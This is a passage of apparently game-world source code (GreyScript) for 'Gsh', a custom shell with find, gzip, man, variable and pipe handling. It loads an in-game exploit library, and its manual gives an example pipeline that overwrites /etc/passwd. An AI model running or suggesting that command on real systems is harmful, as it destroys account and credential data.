  rootDir = CURRENT_PATH
  if args.len == 2 then rootDir = fixRelativePath(args[1])
  dir = HOST_SHELL.host_computer.File(rootDir)
  if not dir then return "find: file not found"
  
  lines = []
  for found in dirSearch(dir, pattern)
    lines.push(found.obj.path.replace(pattern, "<color=red>" + pattern + "</color>"))
  end for
  return lines.join("\n")
end function

// TODO: This is not working correctly, waiting on Ginger
command["gzip"] = function(args)
  if args.len < 1 or (args.len > 1 and args[0][0] != "-" or args[0].len == 1) then
    return "<b>Usage: gzip [opts: -d, k, c] [file]"
  end if

  // Supports only 0-127 chars but reduces the size to 50%
  Compress = function(text)
    o = []
    i = 0
    l = text.len - 1
    while i < l
      o.push(char(bitwise("|", bitwise("<<", code(text[i+1]), 7), code(text[i]))))
      i = i + 2
    end while
    if text.len % 2 != 0 then
      o.push(text[-1])
    end if
    return o.join("")
  end function

  Decompress = function(text)
    o = []
    i = 0
    l = text.len - 1
    while i < l
      o.push(char(bitwise(">>", code(text[i]), 7)))
      o.push(char(bitwise("&", code(text[i]), 127)))
      i = i + 1
    end while
    c = bitwise(">>", code(text[-1]), 7)
    if c != 0 then o.push(char(c))
    o.push(char(bitwise("&", code(text[-1]), 127)))
    return o.join("")
  end function


  // Get options for --keep, --decompress --stdout
  options = { "k": false, "d": false, "c": false }
  flags = args[0]
  if flags[0] == "-" then
    for char in flags.values[1:]
      if options.hasIndex(char) then options[char] = true
    end for
    args.remove(args.indexOf(flags))
  end if

  if options.d then
    split = args[0].split(".")
    if args[0].len < 3 or args[0][-3:] != ".gz" then return "gzip: invalid file name, must be *.gz"
  end if

  file = HOST_SHELL.host_computer.File(fixRelativePath(args[0]))
  if not file then return "gzip: file not found"

  output = ""
  outName = ""

  if options.d then
    output = Decompress(file.get_content)
    outName = file.name[:-3] // Remove .gz at end
  else
    output = Compress(file.get_content)
    outName = file.name + ".gz"
  end if

  if options.c then
    return output
  else if options.k then
    HOST_SHELL.host_computer.touch(parent_path(file.path), outName)
    outFile = HOST_SHELL.host_computer.File(parent_path(file.path) + "/" + outName)
    outFile.set_content(output)
  else
    file.set_content(output)
    file.rename(outName)
  end if

  return ""   
end function

command["man"] = function(args)
  if not args.len then
    lines = ["GSH MANUAL v0.1.0"]
    lines.push("Gsh works just like the normal terminal,")
    lines.push("All script based commands are implemented with the same or similar usage.")
    lines.push("However, there are a few key differences from the normal terminal:")
    
    lines.push("\n+ The <b>pipe</b> operator <b>" + CONFIG.PIPE_OPERATOR + "</b> redirects output of the previous command to the input of the next.")
    lines.push("<b></b>  This means you can leave off certain arguments to commands and have them read from the previous output.")
    lines.push("<b></b>  Example: <b>echo ""gsh"" " + CONFIG.PIPE_OPERATOR + " md5 " + CONFIG.PIPE_OPERATOR + " tee /etc/passwd")
    
    lines.push("\n+ The <b>and</b> operator <b>" + CONFIG.AND_OPERATOR + "</b> runs commands separately, one after the other")
    lines.push("<b></b>  Example: <b>mkdir new " + CONFIG.AND_OPERATOR + " cd new")
    
    lines.push("\n+ Variables are supported, use percent sign <b>%</b> to denote a variable getter")
    lines.push("<b></b>  Example: <b>ME=pot " + CONFIG.AND_OPERATOR + " echo ""Hello, %ME""")
    lines.push("<b></b>  To store or update a variable globally, use the <b>export</b> keyword")
    lines.push("<b></b>  This will save the variable in <b>.gshrc</b> for future usage")
    lines.push("<b></b>  Example: <b>export ME=pot")
    lines.push("<b></b>  Run the command `env` from gsh to list all variables in the session")

    lines.push("\nThe <b>pipe</b> and <b>and</b> characters can be customized in <b>.gshrc")

    lines.push("\nYou can also create your own scripts to be loaded in as usable commands")
    lines.push("These will be available as new commands, or will override built-in Gsh commands with the same name")
    lines.push("Check out <b>" + DATA_PATH + "/README.txt</b> for more information")
    lines.push("\nTo view usage of a specific command, run <b>man [command]")
    lines.push("To list all available commands, run <b>man -")
    return lines.join("\n")
  end if

  if args[0] == "-" then
    lines = ["Default Gsh commands:"]
    for comm in globals.command.indexes.sort
      lines.push("<b></b>  " + comm)
    end for
    if USER_COMMANDS.len then
      lines.push("User supplied commands:")
      for comm in USER_COMMANDS.sort
        lines.push("<b></b>  " + comm)
      end for
    end if
    return lines.join("\n")
  end if

  usage = command_info(args[0] + "_usage")
  if usage != "Unknown info" then return usage

  if USER_COMMANDS.indexOf(args[0]) != null then return "Usage unknown, user supplied command"

  // Built-in commands
  helps = {}
  helps.cd = "cd [target_dir]\nExample: cd ../root/Desktop"
  helps.clear = "clear"
  helps.echo = "echo [string]"
  helps.env = "env"
  helps.exit = "exit"
  helps.file = "file [file]"
  helps.find = "find [file]"
  helps.grep = "grep [opt: -n] [pattern] [file | <stdin>]"
  helps.gzip = "gzip [opts: -d, k, c] [file]"
  helps.man = "man [- | command]"
  helps.md5 = "md5 [opt: -d] [string]"
  helps.pwd = "pwd"
  helps.tee = "<stdin> " + CONFIG.PIPE_OPERATOR + " tee [file]"

  if helps.hasIndex(args[0]) then return "<b>Usage: " + helps[args[0]]

  return "man: unknown command <b>" + args[0]
end function

// Main functions
init = function()
  globals.HOST_SHELL = get_shell
  globals.CURRENT_PATH = current_path
  globals.CRYPTO = loadLibrary("crypto.so")
  globals.META = loadLibrary("metaxploit.so")

  comp = HOST_SHELL.host_computer
  isFirstRun = false

  // Set up data files
  if not comp.File(DATA_PATH) then
    isFirstRun = true
    print("First run detected, initializing...")
    print("Gsh directory created at <b>" + DATA_PATH)
  end if
  comp.create_folder(parent_path(DATA_PATH), DATA_PATH.split("/")[-1])
  comp.touch(DATA_PATH, ".tmp")
  comp.touch(DATA_PATH, ".tmpsrc.src")
  comp.touch(DATA_PATH, ".gshrc")

  // Populate .gshrc if first run
  if isFirstRun then
    cfgFile = comp.File(DATA_PATH + "/.gshrc")
    lines = ["# This is the Gsh config file"]
    lines.push("# Use one key=value pair per line to create environment variables")
    lines.push("# These will be loaded every time Gsh runs")
    lines.push("\n# There are also special variables, they begin with 'GSH_'")
    lines.push("#  Use these to customize Gsh. They will not be loaded as environment variables.")
    lines.push("#  There are a couple variables available for use ONLY in GSH_INPUT_PROMPT. They are %USER% and %CURRENT_PATH%.")
    lines.push("#  The default options are shown below, uncomment and edit to customize.")
    lines.push("\n# GSH_INPUT_PROMPT=" + CONFIG.INPUT_PROMPT)
    lines.push("# GSH_PIPE_OPERATOR=" + CONFIG.PIPE_OPERATOR)
    lines.push("# GSH_AND_OPERATOR=" + CONFIG.AND_OPERATOR)
    cfgFile.set_content(lines.join("\n"))
  end if

  // Create README
  comp.touch(DATA_PATH, "README.txt")
  readme = comp.File(DATA_PATH + "/README.txt")
  if isFirstRun then print("Created <b>" + DATA_PATH + "/README.txt")
  lines = ["Grey Shell v0.1.0\n"]
  lines.push("Create any user scripts you want inside this directory")
  lines.push("If a file ending in .src is found, it will be built into a binary usable by Gsh")
  lines.push("Then you can use the command anywhere in Gsh, and can even override default commands")
  lines.push("\n* User script files must contain a main function with the same name as the file")
  lines.push("  Example: If the file is `hack.src` then it must contain a function named `hack`")
  lines.push("\n* All arguments (and stdin) will be passed into globals.params like any normal program")
  lines.push("\n* The main function MUST return a string - even if it is empty like """"")
  lines.push("  This is the only way for Gsh to communicate with user scripts")
  lines.push("\nFor Gsh usage and command info, run the `man` command in Gsh")
  lines.push("\nGlobal options and environment variables are saved to `.gshrc` in this directory")
  lines.push("Feel free to add them manually, or use the `export` command in Gsh")
  readme.set_content(lines.join("\n"))

  // Load env vars and custom prompt from .gshrc
  readConfigFile
  print("Loaded environment variables from <b>.gshrc")

  // Load user scripts
  loadUserScripts

  print("Gsh ready")
end function

parseAndRunCommands = function(input)
  comp = HOST_SHELL.host_computer
  // Replace vars
  for var in ENV.indexes
    varStr = ENV[var]
    if typeof(varStr) == "list" then varStr = varStr.join(",").replace("""", "")
    input = input.replace("%" + var, varStr)
  end for

  stdio = ""
  for commandEntry in input.trim.split(CONFIG.PIPE_OPERATOR.replace("?", "\?"))
    parts = commandEntry.trim.split(" ")
    comm = parts[0]
    args = []
    if parts.len > 1 then args = parts[1:]
    if stdio.len then args = args + stdio.split(" ")

    if comm == "export" and args.len and args[0].split("=").len == 2 then
      // Export var to cfg file and save in session to keep synced
      split = args[0].split("=")
      val = split[1]
      if val.indexOf(",") != null then val = val.replace("""", "")
      ENV[split[0]] = val
      updateConfigFileVar(split[0], split[1])

    else if comm.split("=").len == 2 then
      // Session variable assignment
      ENV[comm.split("=")[0]] = comm.split("=")[1]
      print("Set variable for session")

    else if comm.len > 2 and comm[:2] == "./" and comp.File(CURRENT_PATH + "/" + comm[2:]) then
      // Allow launching binaries only in current dir with ./
      // Otherwise they always override Gsh commands
      file = comp.File(CURRENT_PATH + "/" + comm[2:])
      if file and file.is_binary then HOST_SHELL.launch(file.path, args.join(" "))
      stdio = ""

    else if USER_COMMANDS.indexOf(comm) != null then
      // User commands to allow overriding defaults ones
      userScriptFile = comp.File(DATA_PATH + "/" + comm)
      tmpFile = comp.File(DATA_PATH + "/.tmp")
      if not userScriptFile or not tmpFile then continue

      HOST_SHELL.launch(userScriptFile.path, args.join(" "))

      // Read response from .tmp file and clear it
      stdio = tmpFile.get_content
      tmpFile.set_content("")

    else if command.hasIndex(comm) then
      // Default commands
      fn = command[comm]
      stdio = fn(args)

    else
      stdio = "Gsh parser error: Command <b>" + comm + "</b> not found"
      break
    end if
  end for
  if stdio != "" then print(stdio)
end function

run = function()
  while 1
    inputStr = user_input(createInputStr(CONFIG.INPUT_PROMPT))
    if ["-h","--help","help"].indexOf(inputStr) != null then inputStr = "man"
    for anded in inputStr.trim.split(CONFIG.AND_OPERATOR.replace("?", "\?"))
      parseAndRunCommands(anded.trim)
    end for
  end while
end function


print("<smallcaps><size=115%><b>Gsh</b></size></smallcaps> v0.1.2 by Pot")
init
run
